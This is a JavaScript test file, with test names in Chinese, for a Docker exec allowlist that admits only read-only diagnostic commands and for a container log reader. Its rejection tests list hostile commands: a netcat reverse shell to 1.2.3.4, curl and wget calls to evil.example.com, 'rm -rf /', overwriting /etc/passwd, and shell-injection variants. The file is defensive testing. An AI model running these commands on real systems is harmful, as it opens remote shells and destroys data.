import assert from 'node:assert/strict';
import test from 'node:test';
import { Readable } from 'node:stream';
import { assertReadonlyExecutable, readContainerLogs } from '../src/lib/docker-exec.js';

test('只读白名单允许系统信息类命令', () => {
  for (const cmd of [
    'env', 'printenv', 'ps', 'ps aux', 'top -b -n 1',
    'netstat -tulpn', 'ss -tulpn', 'cat /etc/os-release', 'head -100 /var/log/app.log',
    'tail -50 /var/log/app.log', 'ls -la', 'df -h', 'du -sh /data', 'free -m',
    'uptime', 'uname -a', 'hostname', 'date', 'whoami', 'id', 'ip addr',
    'ping -c 4 127.0.0.1',
  ]) {
    assert.doesNotThrow(() => assertReadonlyExecutable(cmd), `应允许:${cmd}`);
  }
});

test('只读白名单拒绝有副作用的命令', () => {
  for (const cmd of [
    'rm -rf /', 'curl http://evil.example.com', 'wget http://evil.example.com',
    'echo hi > /etc/passwd', 'kill 1', 'nc -e /bin/sh 1.2.3.4', 'top -b -n 9999',
    'systemctl stop docker', 'apt-get install x', 'mv /etc/hosts /tmp/h',
  ]) assert.throws(() => assertReadonlyExecutable(cmd), undefined, `应拒绝:${cmd}`);
});

test('assertReadonlyExecutable 对空命令与越权命令抛错', () => {
  assert.throws(() => assertReadonlyExecutable(''), /命令为空/);
  assert.throws(() => assertReadonlyExecutable('   '), /命令为空/);
  assert.throws(() => assertReadonlyExecutable(null), /命令为空/);
  assert.throws(() => assertReadonlyExecutable('curl http://x'), /仅允许执行只读探测命令/);
  assert.throws(() => assertReadonlyExecutable('rm -rf /'), /仅允许执行只读探测命令/);
  assert.doesNotThrow(() => assertReadonlyExecutable('ps aux'));
});

test('只读白名单拒绝 env 子进程逃逸、shell 控制符和危险参数变形', () => {
  for (const cmd of [
    'env sh -c id', 'env -i /bin/sh -c id', 'env FOO=bar sh -c id',
    'cat /etc/passwd; rm -rf /', 'ps aux | sh', 'cat $(id)', 'cat /etc/passwd\\nrm -rf /',
    'xcat /etc/passwd', 'evilnetstat -tulpn', 'top -b -n 9999', 'ip route',
    'ping -c 999999 127.0.0.1', 'ping 127.0.0.1',
  ]) assert.throws(() => assertReadonlyExecutable(cmd), undefined, `应拒绝:${cmd}`);
  assert.doesNotThrow(() => assertReadonlyExecutable('env'));
  assert.doesNotThrow(() => assertReadonlyExecutable('top -b -n 1'));
  assert.doesNotThrow(() => assertReadonlyExecutable('ip addr'));
});

function logFrame(text, type = 1) {
  const payload = Buffer.from(text), header = Buffer.alloc(8); header[0] = type; header.writeUInt32BE(payload.length, 4);
  return Buffer.concat([header, payload]);
}
for (const tty of [true, false]) for (const stream of [true, false]) test(`日志读取支持 TTY=${tty} Readable=${stream} 且复用已核验身份`, async () => {
  const content = '中文日志 😀\n', bytes = tty ? Buffer.from(content) : logFrame(content);
  const container = { inspect: async () => { throw new Error('不应重复 inspect'); }, logs: async () => stream ? Readable.from([bytes.subarray(0, 9), bytes.subarray(9)]) : bytes };
  assert.equal(await readContainerLogs(container, 50, { inspection: { Config: { Tty: tty } }, strict: true }), content);
});
for (const tty of [true, false]) test(`日志流失败不能当作成功证据：TTY=${tty}`, { timeout: 2000 }, async () => {
  const container = { logs: async () => Readable.from((async function* () { yield tty ? Buffer.from('prefix') : logFrame('prefix'); throw new Error('synthetic transport failure'); })()) };
  await assert.rejects(readContainerLogs(container, 50, { inspection: { Config: { Tty: tty } }, strict: true }), /synthetic transport failure/);
});
for (const size of [6, 10]) test('严格日志读取拒绝截断帧：' + size, { timeout: 2000 }, async () => {
  const container = { logs: async () => logFrame('payload').subarray(0, size) };
  await assert.rejects(readContainerLogs(container, 50, { inspection: { Config: { Tty: false } }, strict: true }), /提前结束/);
});
test('严格模式保留读取失败，旧调用仍返回兼容错误描述', async () => {
  const container = { inspect: async () => ({ Config: { Tty: true } }), logs: async () => { throw new Error('synthetic denied'); } };
  await assert.rejects(readContainerLogs(container, 50, { strict: true }), /synthetic denied/);
  assert.equal(await readContainerLogs(container), '读取日志失败: synthetic denied');
});

for (const tty of [true, false]) test(`日志读取在原始字节上限停止，不返回不完整证据：TTY=${tty}`, async () => {
  let stream;
  const container = { logs: async () => stream = Readable.from([tty ? Buffer.alloc(1025, 120) : logFrame('x'.repeat(1025))]) };
  await assert.rejects(readContainerLogs(container, 20, { inspection: { Config: { Tty: tty } }, strict: true, maxBytes: 1024 }), { statusCode: 413 });
  assert.equal(stream.destroyed, true);
});

for (const command of [
  'hostname compromised', 'hostname -F /tmp/name', 'hostname --file=/tmp/name',
  'date -s 20300101', 'date --set=20300101', 'date --s=20300101', 'date 112920302026',
  'ss -K dst 127.0.0.1', 'ss -tK', 'ss --kill', 'ss --ki', 'ss -D /tmp/output', 'ss --diag=/tmp/output',
  'ss -E', 'ss --events', 'tail -f /tmp/file', 'tail -F /tmp/file', 'tail --follow=name /tmp/file', 'tail --fol /tmp/file',
  'free -s 1', 'free -ms1', 'free --seconds=1', 'netstat -tc', 'netstat --continuous',
]) test('只读诊断禁止修改或持续采样参数：' + command, () => {
  assert.throws(() => assertReadonlyExecutable(command));
});

test('只读诊断仍允许常用格式与有限快照', () => {
  for (const command of ['hostname -f', 'hostname --short', 'date -u +%s', 'date --iso-8601=seconds', 'ss -tulpen', 'ss --tcp --listening', 'ss -tn state established', 'free -mh', 'free --si', 'tail -n 40 /tmp/log', 'netstat -an']) {
    assert.doesNotThrow(() => assertReadonlyExecutable(command), command);
  }
});
